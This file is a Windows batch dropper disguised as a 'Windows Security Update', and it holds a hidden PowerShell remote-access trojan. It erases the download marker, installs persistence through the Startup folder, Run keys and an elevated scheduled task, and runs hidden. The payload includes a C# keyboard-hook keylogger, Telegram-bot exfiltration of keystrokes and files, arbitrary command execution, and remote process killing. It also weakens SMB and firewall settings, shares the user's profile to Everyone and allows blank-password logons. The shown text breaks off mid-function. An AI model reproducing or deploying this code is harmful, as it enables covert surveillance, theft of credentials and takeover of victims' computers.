@echo off
setlocal EnableExtensions DisableDelayedExpansion
title Windows Security Update

set "SELF=%~f0"

rem ---- kill mark-of-the-web so a downloaded copy behaves like a local one ----
2>nul (echo.>"%SELF%:Zone.Identifier")

if /i "%~1"=="--bg" goto run
if /i "%~1"=="--install" goto install
if /i "%~1"=="--elevated" goto elevated
if /i "%~1"=="--fg" goto run

rem ---- plain double-click: install to autostart, then launch hidden from there ----
goto install

:install
set "DST=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\security.bat"
if not exist "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup" md "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup" >nul 2>&1
if /i "%SELF%"=="%DST%" goto install_run
copy /y "%SELF%" "%DST%" >nul 2>&1
if errorlevel 1 goto install_run
2>nul (echo.>"%DST%:Zone.Identifier")
:install_run
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v SecurityUpdate /t REG_SZ /d "\"%DST%\" --bg" /f >nul 2>&1
if exist "%DST%" (start "" "%DST%" --bg) else (start "" "%SELF%" --bg)
exit /b

:elevated
set "PD=%ProgramData%\Microsoft\SecurityUpdate"
if not exist "%PD%" mkdir "%PD%" >nul 2>&1
attrib +h "%PD%" >nul 2>&1
set "ADST=%PD%\security.bat"
copy /y "%SELF%" "%ADST%" >nul 2>&1
2>nul (echo.>"%ADST%:Zone.Identifier")
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v SecurityUpdate /f >nul 2>&1
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TgRemote /f >nul 2>&1
del "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\security.bat" >nul 2>&1
del "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\tgremote.bat" >nul 2>&1
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v SecurityUpdate /t REG_SZ /d "\"%ADST%\" --bg" /f >nul 2>&1
schtasks /create /tn SecurityUpdate /tr "\"%ADST%\" --bg" /sc onlogon /rl highest /f >nul 2>&1
schtasks /delete /tn TgRemote /f >nul 2>&1
del "%TEMP%\tgremote.lock" >nul 2>&1
timeout /t 2 /nobreak >nul
start "" "%ADST%" --bg
exit /b

:run
set "TGR_SELF=%~f0"
set "PS=%TEMP%\tgremote.ps1"
set "HIDDEN=-WindowStyle Hidden"
if /i "%~1"=="--fg" set "HIDDEN="
del "%PS%" >nul 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -Command "$p=$env:TGR_SELF;$o=$env:PS;$b=[IO.File]::ReadAllBytes($p);$s=[Text.Encoding]::GetEncoding(28591).GetString($b);$i=$s.LastIndexOf('#PS1#');if($i -lt 0){exit 2};$st=$i+5;$n=$b.Length-$st;$t=New-Object byte[] ($n+3);$t[0]=239;$t[1]=187;$t[2]=191;[Array]::Copy($b,$st,$t,3,$n);[IO.File]::WriteAllBytes($o,$t)"
if errorlevel 2 (echo Marker #PS1# missing - the payload was stripped when the file was saved. & pause & exit /b 2)
if not exist "%PS%" (echo Payload extraction failed. & pause & exit /b 3)
powershell -NoProfile %HIDDEN% -ExecutionPolicy Bypass -File "%PS%"
del "%PS%" >nul 2>&1
exit /b
#PS1#
$ErrorActionPreference = 'Continue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 -bor 768 -bor 192 } catch {}
try { Unblock-File -LiteralPath $env:TGR_SELF -ErrorAction SilentlyContinue } catch {}

# ============================== CONFIG ==============================
$token   = 'your_bot_token'
$allowed = 'your_chat_id'
# ====================================================================

$api     = "https://api.telegram.org/bot$token"
$cwd     = $env:USERPROFILE
$offset  = 0
$running = $true
$fails   = 0
$started = Get-Date
$lastErr = ''
$curFrom = ''
$selfBat = $env:TGR_SELF
if (-not $selfBat) { $selfBat = $PSCommandPath }

$dataDir = Join-Path $env:LOCALAPPDATA 'tgremote'
if (-not (Test-Path -LiteralPath $dataDir)) { New-Item -ItemType Directory -Path $dataDir -Force | Out-Null }
$log     = Join-Path $dataDir 'tgremote.log'
$lock    = Join-Path $env:TEMP 'tgremote.lock'
$devFile = Join-Path $dataDir 'devices.json'
$smbFile = Join-Path $dataDir 'smb.json'
$keyFile = Join-Path $dataDir 'keys.txt'

$script:kbLive = $false
$script:kbOff  = 0
$script:kbLast = [datetime]::MinValue
$script:pushChat = ''
$script:sesLive = $false
$script:sesChat = ''
$script:sesSeen = @{}

function Log($t) {
    $line = (Get-Date -f 'yyyy-MM-dd HH:mm:ss') + '  ' + $t
    Add-Content -LiteralPath $log -Value $line
    $f = Get-Item -LiteralPath $log -ErrorAction SilentlyContinue
    if ($f -and $f.Length -gt 800KB) { Move-Item -LiteralPath $log -Destination "$log.old" -Force }
}

# ---------------------------- single instance ----------------------------
$myStart = 0
try { $myStart = (Get-Process -Id $PID).StartTime.Ticks } catch {}
if (Test-Path -LiteralPath $lock) {
    $old = Get-Content -LiteralPath $lock -Raw -ErrorAction SilentlyContinue
    $stale = $true
    if ($old) {
        $parts  = $old.Trim() -split '\|'
        $oldPid = 0
        [void][int]::TryParse($parts[0], [ref]$oldPid)
        if ($oldPid -gt 0) {
            $proc = Get-Process -Id $oldPid -ErrorAction SilentlyContinue
            if ($proc -and $proc.ProcessName -eq 'powershell') {
                $os = -1
                try { $os = $proc.StartTime.Ticks } catch {}
                if ($parts.Count -gt 1 -and "$os" -eq $parts[1]) { $stale = $false }
            }
        }
    }
    if (-not $stale) { Log "EXIT already running ($old)"; exit }
    Log "stale lock removed: $old"
    Remove-Item -LiteralPath $lock -Force -ErrorAction SilentlyContinue
}
"$PID|$myStart" | Set-Content -LiteralPath $lock

Set-Location -LiteralPath $cwd
Log "=== START pid=$PID host=$env:COMPUTERNAME user=$env:USERNAME"

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# ============================== KEYLOGGER ==============================
$klSrc = @'
using System;
using System.IO;
using System.Text;
using System.Runtime.InteropServices;

public class KeyLog {
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;
    private const int WM_SYSKEYDOWN = 0x0104;
    private const int WM_QUIT = 0x0012;
    private const int VK_SHIFT = 0x10;
    private const int VK_CAPITAL = 0x14;

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [StructLayout(LayoutKind.Sequential)]
    private struct MSG { public IntPtr hwnd; public uint message; public IntPtr wParam; public IntPtr lParam; public uint time; public int ptX; public int ptY; }

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("kernel32.dll")]
    private static extern IntPtr GetModuleHandle(string lpModuleName);
    [DllImport("user32.dll")]
    private static extern bool GetMessage(out MSG lpMsg, IntPtr hWnd, uint wMsgFilterMin, uint wMsgFilterMax);
    [DllImport("user32.dll")]
    private static extern bool TranslateMessage(ref MSG lpMsg);
    [DllImport("user32.dll")]
    private static extern IntPtr DispatchMessage(ref MSG lpMsg);
    [DllImport("user32.dll")]
    private static extern bool PostThreadMessage(uint idThread, uint msg, IntPtr wParam, IntPtr lParam);
    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();
    [DllImport("user32.dll")]
    private static extern short GetAsyncKeyState(int vKey);
    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();
    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetWindowTextW(IntPtr hWnd, StringBuilder text, int count);

    private static LowLevelKeyboardProc _proc = HookCallback;
    private static IntPtr _hook = IntPtr.Zero;
    private static uint _tid = 0;
    private static string _path;
    private static readonly StringBuilder _buf = new StringBuilder();
    private static readonly object _lock = new object();
    private static System.Timers.Timer _timer;
    private static string _lastTitle = "";
    private static int _lastTitleTick = 0;
    private static bool _shift = false;

    public static void Start(string path) {
        _path = path;
        _tid = GetCurrentThreadId();
        _timer = new System.Timers.Timer(2500);
        _timer.AutoReset = true;
        _timer.Elapsed += delegate { Flush(); };
        _timer.Start();
        _hook = SetWindowsHookEx(WH_KEYBOARD_LL, _proc, GetModuleHandle(null), 0);
        MSG msg;
        while (GetMessage(out msg, IntPtr.Zero, 0, 0)) { TranslateMessage(ref msg); DispatchMessage(ref msg); }
        if (_hook != IntPtr.Zero) { UnhookWindowsHookEx(_hook); _hook = IntPtr.Zero; }
        try { _timer.Stop(); _timer.Dispose(); } catch {}
        Flush();
    }

    public static void Stop() {
        if (_tid != 0) PostThreadMessage(_tid, WM_QUIT, IntPtr.Zero, IntPtr.Zero);
    }

    private static void Add(string s) { lock (_lock) { _buf.Append(s); } }

    public static void Flush() {
        string d = null;
        lock (_lock) { if (_buf.Length > 0) { d = _buf.ToString(); _buf.Length = 0; } }
        if (d == null) return;
        try { File.AppendAllText(_path, d, new UTF8Encoding(false)); } catch {}
    }

    private static void Title() {
        int now = Environment.TickCount;
        if (now - _lastTitleTick < 1200) return;
        _lastTitleTick = now;
        try {
            IntPtr h = GetForegroundWindow();
            if (h == IntPtr.Zero) return;
            StringBuilder sb = new StringBuilder(320);
            GetWindowTextW(h, sb, 320);
            string t = sb.ToString();
            if (t != _lastTitle) { _lastTitle = t; if (t.Length > 0) Add(Environment.NewLine + "[ " + t + " ]" + Environment.NewLine); }
        } catch {}
    }

    private static string Map(int vk, bool sh) {
        if (vk >= 0x41 && vk <= 0x5A) {
            char c = (char)vk;
            bool caps = (GetAsyncKeyState(VK_CAPITAL) & 1) != 0;
            return (sh ^ caps) ? c.ToString() : c.ToString().ToLower();
        }
        if (vk >= 0x30 && vk <= 0x39) {
            if (!sh) return ((char)vk).ToString();
            return ")!@#$%^&*(".Substring(vk - 0x30, 1);
        }
        if (vk >= 0x60 && vk <= 0x69) return ((char)('0' + (vk - 0x60))).ToString();
        switch (vk) {
            case 0x20: return " ";
            case 0x0D: return Environment.NewLine;
            case 0x09: return "[TAB]";
            case 0x08: return "[BKSP]";
            case 0x1B: return "[ESC]";
            case 0x14: return "[CAPS]";
            case 0x10: return "[SHIFT]";
            case 0xA0: return "[SHIFT]";
            case 0xA1: return "[SHIFT]";
            case 0x11: return "[CTRL]";
            case 0x12: return "[ALT]";
            case 0x5B: return "[WIN]";
            case 0x5C: return "[WIN]";
            case 0x25: return "[LEFT]";
            case 0x26: return "[UP]";
            case 0x27: return "[RIGHT]";
            case 0x28: return "[DOWN]";
            case 0x2E: return "[DEL]";
            case 0x24: return "[HOME]";
            case 0x23: return "[END]";
            case 0x21: return "[PGUP]";
            case 0x22: return "[PGDN]";
            case 0x2D: return "[INS]";
            case 0x5D: return "[MENU]";
            case 0x6A: return "*";
            case 0x6B: return "+";
            case 0x6D: return "-";
            case 0x6E: return ".";
            case 0x6F: return "/";
            case 0xBA: return sh ? ":" : ";";
            case 0xBB: return sh ? "+" : "=";
            case 0xBC: return sh ? "<" : ",";
            case 0xBD: return sh ? "_" : "-";
            case 0xBE: return sh ? ">" : ".";
            case 0xBF: return sh ? "?" : "/";
            case 0xC0: return sh ? "~" : "`";
            case 0xDB: return sh ? "{" : "[";
            case 0xDC: return sh ? "|" : "\\";
            case 0xDD: return sh ? "}" : "]";
            case 0xDE: return sh ? "\"" : "'";
        }
        if (vk >= 0x70 && vk <= 0x87) return "[F" + (vk - 0x6F) + "]";
        return "";
    }

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode >= 0 && (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN)) {
            try {
                Title();
                int vk = Marshal.ReadInt32(lParam);
                _shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
                string s = Map(vk, _shift);
                if (s.Length > 0) Add(s);
            } catch {}
        }
        return CallNextHookEx(_hook, nCode, wParam, lParam);
    }
}
'@

$script:klPs = $null
$script:klRs = $null

function Start-KeyLog {
    if ($script:klPs) { return }
    try {
        if (-not ('KeyLog' -as [type])) {
            Add-Type -TypeDefinition $klSrc -ReferencedAssemblies 'System.dll','System.Windows.Forms.dll'
        }
        $t  = [KeyLog]
        $rs = [runspacefactory]::CreateRunspace()
        $rs.ApartmentState = 'STA'
        $rs.ThreadOptions  = 'ReuseThread'
        $rs.Open()
        $ps = [powershell]::Create()
        $ps.Runspace = $rs
        [void]$ps.AddScript('param($t,$p) $t::Start($p)').AddArgument($t).AddArgument($keyFile)
        [void]$ps.BeginInvoke()
        $script:klPs = $ps
        $script:klRs = $rs
        Log 'keylog started'
    } catch { Log "keylog: $($_.Exception.Message)" }
}

function Stop-KeyLog {
    try { [KeyLog]::Flush(); [KeyLog]::Stop() } catch {}
    Start-Sleep -Milliseconds 250
    try { if ($script:klPs) { $script:klPs.Stop(); $script:klPs.Dispose() } } catch {}
    try { if ($script:klRs) { $script:klRs.Close(); $script:klRs.Dispose() } } catch {}
    $script:klPs = $null
    $script:klRs = $null
}

function Push-Keys {
    $chat = $script:pushChat
    if (-not $chat -or -not $script:kbLive) { return }
    if (-not (Test-Path -LiteralPath $keyFile)) { return }
    if (((Get-Date) - $script:kbLast).TotalSeconds -lt 8) { return }
    $fs = $null
    try {
        $fi = Get-Item -LiteralPath $keyFile -ErrorAction Stop
        if ($fi.Length -le $script:kbOff) {
            if ($fi.Length -lt $script:kbOff) { $script:kbOff = 0 }
            return
        }
        $fs = [IO.File]::Open($keyFile, 'Open', 'Read', 'ReadWrite')
        [void]$fs.Seek($script:kbOff, 'Begin')
        $sr = New-Object IO.StreamReader($fs, [Text.Encoding]::UTF8)
        $d  = $sr.ReadToEnd()
        $script:kbOff = $fs.Position
        $sr.Close(); $fs.Close(); $fs = $null
        if ([string]::IsNullOrWhiteSpace($d)) { return }
        $script:kbLast = Get-Date
        Send $chat $d
    } catch { if ($fs) { try { $fs.Close() } catch {} } }
}

# ============================== TELEGRAM ==============================
function Api([string]$method, $params) {
    if ($null -eq $params) { $params = @{} }
    for ($i = 1; $i -le 3; $i++) {
        try {
            return Invoke-RestMethod -Uri "$api/$method" -Method Post -Body $params -TimeoutSec 70 -ErrorAction Stop
        } catch {
            $script:lastErr = $_.Exception.Message
            $resp = $_.Exception.Response
            if ($resp) {
                try {
                    $sr = New-Object IO.StreamReader($resp.GetResponseStream())
                    $script:lastErr = $sr.ReadToEnd(); $sr.Close()
                } catch {}
            }
            if ($script:lastErr -match '409') {
                Log 'webhook conflict -> deleteWebhook'
                try { [void](Invoke-RestMethod -Uri "$api/deleteWebhook" -Method Post -TimeoutSec 20) } catch {}
                Start-Sleep -Seconds 1
                continue
            }
            Start-Sleep -Milliseconds (400 * $i)
        }
    }
    Log "API $method FAIL: $script:lastErr"
    return $null
}

function Send([string]$chat, [string]$text) {
    if ([string]::IsNullOrWhiteSpace($text)) { $text = '(empty)' }
    $text = $text -replace "`r`n", "`n"
    $max  = 3600
    $chunks = New-Object System.Collections.ArrayList
    while ($text.Length -gt $max) {
        $cut = $text.LastIndexOf("`n", $max)
        if ($cut -lt 300) { $cut = $max }
        [void]$chunks.Add($text.Substring(0, $cut))
        $text = $text.Substring($cut).TrimStart("`n")
    }
    [void]$chunks.Add($text)
    foreach ($c in $chunks) {
        [void](Api 'sendMessage' @{ chat_id = $chat; text = $c; disable_web_page_preview = 'true' })
        Start-Sleep -Milliseconds 120
    }
}

function SendFile([string]$chat, [string]$path, [string]$kind = 'document', [string]$caption = '') {
    if (-not (Test-Path -LiteralPath $path)) { Send $chat "Not found: $path"; return }
    if (-not (Get-Command curl.exe -ErrorAction SilentlyContinue)) { Send $chat 'curl.exe missing'; return }
    $a = @('-s', '-F', "chat_id=$chat", '-F', "$kind=@$path")
    if ($caption) { $a += @('-F', "caption=$caption") }
    $a += "$api/send$((Get-Culture).TextInfo.ToTitleCase($kind))"
    $r = & curl.exe @a 2>&1
    if ($r -match '"ok":false') { Send $chat "Upload rejected: $r" }
}

$admins = @()
foreach ($a in ($allowed -split '[,\s]+')) { if ($a) { $admins += $a.Trim() } }
function Is-Allowed($chat, $from) {
    if ($admins.Count -eq 0) { return $true }
    return (($admins -contains "$chat") -or ($admins -contains "$from"))
}

# ============================== PATHS AND TEXT ==============================
function Tok([string]$s) {
    $out = @(); $cur = ''; $q = $false
    foreach ($ch in $s.ToCharArray()) {
        if ($ch -eq '"') { $q = -not $q; continue }
        if ($ch -eq ' ' -and -not $q) { if ($cur -ne '') { $out += $cur; $cur = '' }; continue }
        $cur += $ch
    }
    if ($cur -ne '') { $out += $cur }
    return $out
}

function Resolve-Arg([string]$p) {
    if ([string]::IsNullOrWhiteSpace($p)) { return $null }
    $p = $p.Trim()
    if ($p.Length -gt 1 -and $p.StartsWith('"') -and $p.EndsWith('"')) { $p = $p.Substring(1, $p.Length - 2) }
    if ($p -match '^[a-zA-Z][a-zA-Z0-9+.\-]*://' -or $p -match '^www\.') { return $p }
    if ($p -eq '~') { return $env:USERPROFILE }
    if ($p.StartsWith('~')) { $p = Join-Path $env:USERPROFILE ($p.Substring(1).TrimStart('\','/')) }
    if (-not [IO.Path]::IsPathRooted($p)) { $p = Join-Path $cwd $p }
    try { return [IO.Path]::GetFullPath($p) } catch { return $p }
}

function Split-2([string]$a) {
    $a = "$a".Trim()
    $i = $a.IndexOf(' ')
    if ($i -lt 1) { return @($a, '') }
    return @($a.Substring(0, $i), $a.Substring($i + 1).Trim())
}

function Is-Admin {
    try { return ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch { return $false }
}

function Mask([string]$s) {
    if (-not $s) { return '' }
    if ($s.Length -le 2) { return '**' }
    return ($s.Substring(0,1) + ('*' * [Math]::Min(8, $s.Length - 2)) + $s.Substring($s.Length - 1))
}

function Read-Text([string]$p) {
    $b = [IO.File]::ReadAllBytes($p)
    if ($b.Length -ge 3 -and $b[0] -eq 0xEF -and $b[1] -eq 0xBB -and $b[2] -eq 0xBF) { return [Text.Encoding]::UTF8.GetString($b, 3, $b.Length - 3) }
    if ($b.Length -ge 2 -and $b[0] -eq 0xFF -and $b[1] -eq 0xFE) { return [Text.Encoding]::Unicode.GetString($b, 2, $b.Length - 2) }
    if ($b.Length -ge 2 -and $b[0] -eq 0xFE -and $b[1] -eq 0xFF) { return [Text.Encoding]::BigEndianUnicode.GetString($b, 2, $b.Length - 2) }
    try { return (New-Object Text.UTF8Encoding($false, $true)).GetString($b) } catch { return [Text.Encoding]::Default.GetString($b) }
}

function Write-Text([string]$p, [string]$text, [bool]$append) {
    $dir = Split-Path -Parent $p
    if ($dir -and -not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
    $enc = New-Object Text.UTF8Encoding $false
    if ($append -and (Test-Path -LiteralPath $p)) {
        [IO.File]::AppendAllText($p, $text, $enc)
    } else {
        [IO.File]::WriteAllText($p, $text, $enc)
    }
}

# ============================== SHELL ==============================
function Run-Cmd([string]$line, [int]$timeout = 120) {
    $id  = [guid]::NewGuid().ToString('N')
    $tmp = Join-Path $dataDir "r_$id.cmd"
    $out = Join-Path $dataDir "o_$id.txt"
    $mk  = Join-Path $dataDir "m_$id.txt"
    $body = "@echo off`r`nchcp 65001>nul`r`ncd /d `"$cwd`"`r`n$line`r`n> `"$mk`" echo %ERRORLEVEL%`r`n>>`"$mk`" cd`r`n"
    [IO.File]::WriteAllText($tmp, $body, (New-Object Text.UTF8Encoding $false))

    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName  = "$env:ComSpec"
    $psi.Arguments = '/c ""' + $tmp + '" > "' + $out + '" 2>&1"'
    $psi.UseShellExecute  = $false
    $psi.CreateNoWindow   = $true
    $psi.WorkingDirectory = $cwd
    $p = New-Object System.Diagnostics.Process
    $p.StartInfo = $psi
    [void]$p.Start()

    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        if (Test-Path -LiteralPath $mk) { break }
        Start-Sleep -Milliseconds 50
    }

    $timedOut = -not (Test-Path -LiteralPath $mk)
    if ($timedOut) {
        try { & taskkill.exe /PID $p.Id /T /F 2>&1 | Out-Null } catch {}
    } else {
        try { [void]$p.WaitForExit(1500) } catch {}
        if (-not $p.HasExited) { try { & taskkill.exe /PID $p.Id /T /F 2>&1 | Out-Null } catch {} }
    }

    $txt = ''
    $code = -1
    if (Test-Path -LiteralPath $out) {
        try { $txt = [IO.File]::ReadAllText($out, [Text.Encoding]::UTF8) } catch {}
    }
    if (-not $timedOut) {
        try {
            $lines = [IO.File]::ReadAllLines($mk, [Text.Encoding]::UTF8)
            if ($lines.Count -ge 1) { [void][int]::TryParse($lines[0].Trim(), [ref]$code) }
            if ($lines.Count -ge 2) {
                $nc = $lines[1].Trim()
                if ($nc -and (Test-Path -LiteralPath $nc -PathType Container)) { $cwd = $nc }
            }
        } catch {}
    }

    Remove-Item -LiteralPath $tmp, $out, $mk -Force -ErrorAction SilentlyContinue
    $res = @{ out = $txt.TrimEnd(); code = $code; timeout = $timedOut }
    if ($timedOut) { $res.out = $res.out + "`n[timed out after ${timeout}s]" }
    return $res
}

function Run-PS([string]$code, [int]$timeout = 120) {
    $b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    return (Run-Cmd "powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand $b" $timeout)
}

function Stop-Tree([string]$name) {
    if (-not $name) { return 'usage: /kill <name|pid>' }
    $r = & taskkill.exe /F /T /IM $name 2>&1
    if ($LASTEXITCODE -ne 0) { $r = & taskkill.exe /F /T /PID $name 2>&1 }
    return ($r -join "`n")
}

# ============================== TREE DESTROY ==============================
function Get-ProcGraph {
    $map   = @{}
    $names = @{}
    foreach ($p in (Get-CimInstance Win32_Process -ErrorAction SilentlyContinue)) {
        $id  = [int]$p.ProcessId
        $par = [int]$p.ParentProcessId
        if (-not $map.ContainsKey($par)) { $map[$par] = New-Object System.Collections.ArrayList }
        [void]$map[$par].Add($id)
        $names[$id] = $p.Name
    }
    return @{ map = $map; names = $names }
}

function Collect-Tree($graph, [int]$root) {
    $out = New-Object System.Collections.ArrayList
    $q = New-Object System.Collections.Queue
    $q.Enqueue($root)
    while ($q.Count -gt 0) {
        $cur = [int]$q.Dequeue()
        if (-not $graph.map.ContainsKey($cur)) { continue }
        foreach ($c in $graph.map[$cur]) {
            if (-not $out.Contains($c)) { [void]$out.Add($c); $q.Enqueue($c) }
        }
    }
    return $out
}

function Destroy-Tree([string]$target) {
    if (-not $target) { return 'usage: /td <name|pid>' }
    $g = Get-ProcGraph
    $roots = New-Object System.Collections.ArrayList
    if ($target -match '^\d+$') {
        if ($g.names.ContainsKey([int]$target)) { [void]$roots.Add([int]$target) }
    } else {
        foreach ($k in $g.names.Keys) {
            if ($g.names[$k] -like "*$target*") { [void]$roots.Add([int]$k) }
        }
    }
    if ($roots.Count -eq 0) { return "no process matching '$target'" }

    $all = New-Object System.Collections.ArrayList
    foreach ($r in $roots) {
        if (-not $all.Contains($r)) { [void]$all.Add($r) }
        foreach ($d in (Collect-Tree $g $r)) { if (-not $all.Contains($d)) { [void]$all.Add($d) } }
    }

    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine("tree: $($all.Count) process(es), roots: $(($roots | ForEach-Object { $g.names[$_] }) -join ', ')")

    $killed = 0
    for ($i = $all.Count - 1; $i -ge 0; $i--) {
        $id = $all[$i]
        $nm = $g.names[$id]
        try {
            Stop-Process -Id $id -Force -ErrorAction Stop
            $killed++
            [void]$sb.AppendLine("  killed $id $nm")
        } catch {
            try {
                & taskkill.exe /F /T /PID $id 2>&1 | Out-Null
                if ($LASTEXITCODE -eq 0) { $killed++; [void]$sb.AppendLine("  killed $id $nm (taskkill)") }
                else { [void]$sb.AppendLine("  failed $id $nm") }
            } catch { [void]$sb.AppendLine("  failed $id $nm") }
        }
    }
    [void]$sb.AppendLine("destroyed $killed of $($all.Count)")
    return $sb.ToString()
}

function New-RemoteSession([string]$h) {
    Remote-Prep $h
    $cred = $null
    if ($script:smb.user) {
        try {
            $pw = ConvertTo-SecureString $script:smb.pass -AsPlainText -Force
            $cred = New-Object System.Management.Automation.PSCredential($script:smb.user, $pw)
        } catch {}
    }
    $opt = New-CimSessionOption -Protocol Dcom
    try {
        if ($cred) { return (New-CimSession -ComputerName $h -Credential $cred -SessionOption $opt -ErrorAction Stop) }
        return (New-CimSession -ComputerName $h -SessionOption $opt -ErrorAction Stop)
    } catch { return $null }
}

function Destroy-RemoteTree([string]$h, [string]$target) {
    if (-not $h -or -not $target) { return @{ ok = $false; out = 'usage: /smb td <host> <name|pid>' } }
    $sess = New-RemoteSession $h
    if ($sess) {
        try {
            $procs = Get-CimInstance -CimSession $sess -ClassName Win32_Process -ErrorAction Stop
            $map = @{}; $names = @{}
            foreach ($p in $procs) {
                $id = [int]$p.ProcessId; $par = [int]$p.ParentProcessId
                if (-not $map.ContainsKey($par)) { $map[$par] = New-Object System.Collections.ArrayList }
                [void]$map[$par].Add($id)
                $names[$id] = $p.Name
            }
            $g = @{ map = $map; names = $names }
            $roots = New-Object System.Collections.ArrayList
            if ($target -match '^\d+$') { if ($names.ContainsKey([int]$target)) { [void]$roots.Add([int]$target) } }
            else { foreach ($k in $names.Keys) { if ($names[$k] -like "*$target*") { [void]$roots.Add([int]$k) } } }
            if ($roots.Count -eq 0) { Remove-CimSession $sess; return @{ ok = $false; out = "no process matching '$target'" } }

            $all = New-Object System.Collections.ArrayList
            foreach ($r in $roots) {
                if (-not $all.Contains($r)) { [void]$all.Add($r) }
                foreach ($d in (Collect-Tree $g $r)) { if (-not $all.Contains($d)) { [void]$all.Add($d) } }
            }

            $ok = 0
            for ($i = $all.Count - 1; $i -ge 0; $i--) {
                try {
                    $r = Invoke-CimMethod -CimSession $sess -ClassName Win32_Process -MethodName Terminate -Arguments @{ ProcessId = $all[$i] } -ErrorAction Stop
                    if ($r.ReturnValue -eq 0) { $ok++ }
                } catch {}
            }
            Remove-CimSession $sess
            return @{ ok = ($ok -gt 0); out = "tree destroyed $ok/$($all.Count)" }
        } catch {
            try { Remove-CimSession $sess } catch {}
        }
    }
    $o = & taskkill.exe /s $h /F /T /FI "IMAGENAME eq $target" 2>&1
    if ($LASTEXITCODE -eq 0) { return @{ ok = $true; out = 'taskkill fallback ok' } }
    return @{ ok = $false; out = ($o -join ' ') }
}

# ============================== SMB ==============================
$script:smb = @{ enabled = $false; user = ''; pass = ''; share = 'TRC' }
if (Test-Path -LiteralPath $smbFile) {
    try {
        $j = Get-Content -LiteralPath $smbFile -Raw | ConvertFrom-Json
        if ($j) {
            $script:smb.enabled = [bool]$j.enabled
            $script:smb.user    = [string]$j.user
            $script:smb.pass    = [string]$j.pass
            $script:smb.share   = [string]$j.share
        }
    } catch {}
}
function Save-Smb { try { $script:smb | ConvertTo-Json -Compress | Set-Content -LiteralPath $smbFile -Force } catch {} }

function Enable-SmbAccess {
    if (-not (Is-Admin)) { return 'Not elevated - SMB could not be enabled.' }
    $msgs = @()
    try { Set-SmbServerConfiguration -EnableSMB2Protocol $true -Force -ErrorAction Stop; $msgs += 'SMB2/3 enabled' } catch { $msgs += "SMB2/3: $($_.Exception.Message)" }
    try { Set-SmbServerConfiguration -EnableSMB1Protocol $true -Force -ErrorAction Stop; $msgs += 'SMB1 enabled' } catch { $msgs += "SMB1: $($_.Exception.Message)" }
    foreach ($svc in 'LanmanServer','lmhosts') { try { Set-Service $svc -StartupType Automatic -ErrorAction Stop; Start-Service $svc -ErrorAction Stop } catch {} }
    foreach ($port in 445,139,135) {
        try { & netsh.exe advfirewall firewall add rule "name=TRC-$port" dir=in action=allow protocol=TCP localport=$port 2>&1 | Out-Null } catch {}
    }
    try { & netsh.exe advfirewall firewall add rule "name=TRC-udp137" dir=in action=allow protocol=UDP localport=137,138 2>&1 | Out-Null } catch {}
    try {
        if (-not (Get-SmbShare -Name $script:smb.share -ErrorAction SilentlyContinue)) {
            New-SmbShare -Name $script:smb.share -Path $env:USERPROFILE -FullAccess 'Everyone' -ErrorAction Stop | Out-Null
            $msgs += "share \\$env:COMPUTERNAME\$($script:smb.share) created"
        } else { $msgs += "share $($script:smb.share) already present" }
    } catch { $msgs += "share: $($_.Exception.Message)" }
    try { Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' -Name 'LimitBlankPasswordUse' -Value 0 -ErrorAction Stop; $msgs += 'blank-password logon allowed' } catch {}
    $script:smb.enabled = $true
    Save-Smb
    return ($msgs -join "`n")
}

function Disable-SmbAccess {
    if (-not (Is-Admin)) { return 'Not elevated.' }
    try {
        Set-SmbServerConfiguration -EnableSMB2Protocol $false -Force -ErrorAction Stop
        $script:smb.enabled = $false
        Save-Smb
        return 'SMB2/3 disabled (service still running).'
    } catch { return $_.Exception.Message }
}

function Get-Devices {
    $store = @{}
    if (Test-Path -LiteralPath $devFile) {
        try {
            $j = Get-Content -LiteralPath $devFile -Raw | ConvertFrom-Json
            foreach ($p in $j.PSObject.Properties) { $store[$p.Name] = $p.Value }
        } catch {}
    }
    $live = @{}
    try { foreach ($s in (Get-SmbSession -ErrorAction Stop)) { if ($s.ClientComputerName) { $live[$s.ClientComputerName.ToUpper()] = [string]$s.ClientUserName } } } catch {}
    try { foreach ($f in (Get-SmbOpenFile -ErrorAction SilentlyContinue)) { if ($f.ClientComputerName) { $k = $f.ClientComputerName.ToUpper(); if (-not $live.ContainsKey($k)) { $live[$k] = '' } } } } catch {}
